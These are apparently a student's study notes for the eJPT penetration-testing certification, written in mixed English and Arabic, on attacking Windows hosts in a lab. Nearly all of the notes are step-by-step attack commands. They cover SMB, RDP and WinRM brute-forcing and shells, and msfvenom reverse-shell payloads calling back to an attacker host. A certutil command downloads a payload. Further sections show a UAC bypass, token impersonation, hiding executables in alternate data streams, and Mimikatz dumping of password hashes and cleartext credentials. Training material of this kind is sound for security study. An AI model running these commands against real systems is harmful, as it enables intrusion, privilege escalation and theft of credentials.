# eJPT - Course 5: System/Host Based Attacks (Windows)

#eJPT #windows #privilege-escalation #exploitation #mimikatz #pentest

---

## 📌 Overview

```
Course 5 - Windows Topics:
├── SMB Exploitation with PsExec
├── RDP Exploitation
├── WinRM Exploitation
├── Windows Privilege Escalation
│   ├── Kernel Exploits
│   ├── Bypassing UAC with UACMe
│   └── Access Token Impersonation
├── Alternate Data Streams (ADS)
└── Windows Credential Dumping
    ├── Unattend.xml
    └── Mimikatz / Kiwi
```

---

## 🔴 SMB Exploitation with PsExec (Port 445)

### الخطوة 1: Nmap Scan
```bash
nmap -sC -sV -sS -p- -O -T4 10.2.2.2
```

### الخطوة 2: Brute-force على Credentials
```bash
# جوا msfconsole
search smb_login
use auxiliary/scanner/smb/smb_login
# set USER_FILE و PASS_FILE
```

### الخطوة 3: Exploitation

#### بـ Python Script
```bash
psexec.py Administrator@10.2.24.221 cmd.exe
# هيطلب الـ password بعدين
```

#### بـ Metasploit
```bash
search psexec
use exploit/windows/smb/psexec
```

---

## 🖥️ RDP Exploitation (Port 3389)

> [!warning] RDP مش بيكون دايماً على البورت 3389 الافتراضي!

### الخطوة 1: اكتشاف الـ RDP Port
```bash
search rdp_scanner
use auxiliary/scanner/rdp/rdp_scanner
```

### الخطوة 2: Brute-force بـ Hydra
```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users \
      -P /usr/share/metasploit-framework/data/wordlists/unix_passwords \
      rdp://10.2.24.86 -s 3333
```

| Flag | المعنى |
|------|--------|
| `-L` | ملف الـ usernames |
| `-P` | ملف الـ passwords |
| `-s` | تحديد الـ port |

### الخطوة 3: الاتصال بـ xfreerdp
```bash
xfreerdp /u:david /p:omnitrix_9901 /v:target.ine.local:3389
```

---

## 🔌 WinRM Exploitation (Port 5985)

> **WinRM** = زي SSH بس لـ Windows، بدون GUI

### الخطوة 1: Brute-force بـ CrackMapExec
```bash
crackmapexec winrm 10.2.18.45 -u administrator \
-p /usr/share/metasploit-framework/data/wordlists/unix_passwords
```

### الخطوة 2: تنفيذ Command
```bash
crackmapexec winrm 10.2.18.45 -u administrator -p tinkerbell -x "whoami"
```

### الخطوة 3: فتح Shell بـ evil-winrm
```bash
evil-winrm -u administrator -p 'tinkerbell' -i 10.2.18.45
```

### الخطوة 4: Meterpreter Shell بـ Metasploit
```bash
search winrm_script
use exploit/windows/winrm/winrm_script_exec
# مهم: set FORCE_VBS true
# لو ما اشتغلتش من أول مرة، كرر run
```

---

## ⬆️ Windows Privilege Escalation

### 1️⃣ Kernel Exploits

```bash
# الطريقة السريعة
getsystem    # بيشتغل أحياناً مباشرة

# لو فشل → استخدم Local Exploit Suggester
search suggester
use post/multi/recon/local_exploit_suggester
run
```

**الأداة اليدوية:**
```
https://github.com/strozfriedberg/Windows-Exploit-Suggester
```
> بتقارن الـ patches الموجودة بـ Microsoft Vulnerability Database

---

### 2️⃣ Bypassing UAC with UACMe

```
https://github.com/hfiref0x/UACME
```

#### الخطوات بالكامل:

```bash
# 1. بعد الـ exploitation، اعمل local enumeration
sysinfo
pgrep explorer
migrate <PID>
getuid
getprivs

# 2. تحويل لـ shell
shell

# 3. فحص المستخدمين
net users
net localgroup administrators
```

```bash
# 4. اعمل payload بـ msfvenom
msfvenom -p windows/meterpreter/reverse_tcp \
LHOST=10.10.5.2 LPORT=1234 -f exe > backdoor.exe

# 5. شغّل listener
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.10.5.2
set LPORT 1234
run
```

```bash
# 6. ارفع الملفات على الـ target
upload backdoor.exe
upload Akagai64.exe

# 7. شغّل UACMe (رقم 23)
.\Akagai64.exe 23 C:\Temp\backdoor.exe
```

> بعد التشغيل هيفتح Meterpreter session بصلاحيات مرتفعة ✅

```bash
# 8. migrate لـ NT Authority
ps
migrate <NT_Authority_PID>
```

---

### 3️⃣ Access Token Impersonation

#### الصلاحيات المطلوبة

| Privilege | المعنى |
|-----------|--------|
| `SeAssignPrimaryToken` | السماح بـ token impersonation |
| `SeCreateToken` | إنشاء token بصلاحيات Admin |
| `SeImpersonatePrivilege` | إنشاء process تحت security context مستخدم تاني |

#### الخطوات:

```bash
# 1. بعد الـ exploitation
pgrep explorer
migrate <PID>

# 2. فحص الصلاحيات
getprivs    # دور على SeImpersonatePrivilege

# 3. تحميل incognito
load incognito

# 4. عرض الـ tokens المتاحة
list_tokens -u

# 5. Impersonate
impersonate_token "ATTACKDEFENSE\Administrator"

# 6. تحقق وmigrate
getuid
migrate <PID>
getprivs    # هتلاقي صلاحيات أكتر
```

---

## 🗂️ Alternate Data Streams (ADS)

> تقنية لإخفاء ملفات داخل ملفات في NTFS

```cmd
# إنشاء ملف بـ hidden stream
notepad test.txt:secret.txt

# إخفاء executable داخل log file
type payload.exe > windowslog.txt:WinPeas.exe

# تشغيل الملف المخفي
start windowslog.txt:WinPeas.exe

# لو Access Denied → اعمل mklink
cd C:\Windows\System32
mklink windows123.exe C:\Temp\windowslog.txt:WinPeas.exe
windows123.exe
```

---

## 🔑 Windows Credential Dumping

### الطريقة 1: Unattend.xml

```bash
# 1. اعمل payload
msfvenom -p windows/x64/meterpreter/reverse_tcp \
LHOST=10.10.5.2 LPORT=1234 -f exe > payload.exe

# 2. هوست الـ payload
python -m SimpleHTTPServer 80

# 3. على الـ victim machine (cmd)
certutil -urlcache -f http://<KALI_IP>/payload.exe payload.exe
```

```bash
# 4. بعد الـ Meterpreter session، ابحث عن Unattend.xml
search -f Unattend.xml

# أو مباشرة في المسار
# C:\Windows\Panther\Unattend.xml

# 5. حمّل الملف
download Unattend.xml

# 6. فك تشفير الـ Base64 password
base64 -d file.txt
```

> [!tip] بعد كده استخدم `psexec` بالـ credentials اللي لقيتها

---

### الطريقة 2: Mimikatz / Kiwi

> [!important] Mimikatz محتاج **NT Authority SYSTEM** عشان يشتغل صح

```bash
# 1. بعد الـ exploitation
search badblue
use exploit/windows/http/badblue_passthru

# 2. Migrate لـ lsass
pgrep lsass
migrate <lsass_PID>

# 3. تحميل kiwi (Mimikatz مدمج في Metasploit)
load kiwi
?    # عرض help menu

# 4. Dump الـ Hashes
lsa_dump_sam        # SAM database hashes
lsa_dump_secrets    # LSA secrets
```

#### استخدام Mimikatz.exe مباشرة

```bash
# رفع الملف
upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe

# داخل mimikatz
privilege::debug      # لازم يرجع '20' OK

lsadump::sam          # dump SAM hashes
lsadump::secrets      # dump LSA secrets
sekurlsa::logonpasswords   # passwords بـ clear-text (حسب الـ config)
```

| Command | الاستخدام |
|---------|-----------|
| `privilege::debug` | التحقق من الصلاحيات (لازم = 20 OK) |
| `lsadump::sam` | استخراج SAM hashes |
| `lsadump::secrets` | استخراج LSA secrets |
| `sekurlsa::logonpasswords` | passwords بـ clear-text |

---

## 🗂️ Quick Reference - أهم الـ Modules والأدوات

| الهجوم | الأداة / Module |
|--------|----------------|
| SMB PsExec | `exploit/windows/smb/psexec` أو `psexec.py` |
| RDP Brute-force | `hydra` + `xfreerdp` |
| WinRM | `crackmapexec` + `evil-winrm` |
| Kernel Exploit | `post/multi/recon/local_exploit_suggester` |
| UAC Bypass | UACMe + `msfvenom` |
| Token Impersonation | `load incognito` → `impersonate_token` |
| Credential Dump | `load kiwi` → `lsa_dump_sam` |
| Mimikatz Manual | `lsadump::sam` / `sekurlsa::logonpasswords` |

---

## 🔗 Related Notes

- [[eJPT - Course 4 - Vulnerability Assessment]]
- [[eJPT - Course 5 - Linux Attacks]]
- [[Pass-The-Hash Techniques]]
- [[Metasploit Basics]]
- [[Mimikatz Cheatsheet]]

---

*Last Updated: 2025 | Source: eJPT Course 5 Notes - Windows Section*
